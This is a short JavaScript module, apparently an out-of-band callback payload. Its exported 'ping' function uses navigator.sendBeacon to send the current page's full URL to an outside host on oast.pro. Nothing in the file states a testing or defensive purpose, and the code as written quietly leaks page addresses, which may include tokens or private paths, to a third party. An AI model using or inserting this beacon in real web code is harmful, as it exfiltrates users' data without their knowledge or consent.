var H="abc123xyz789.oast.pro";
function ping(){ navigator.sendBeacon("https://"+H+"/c", document.location.href); }
module.exports={ping:ping};
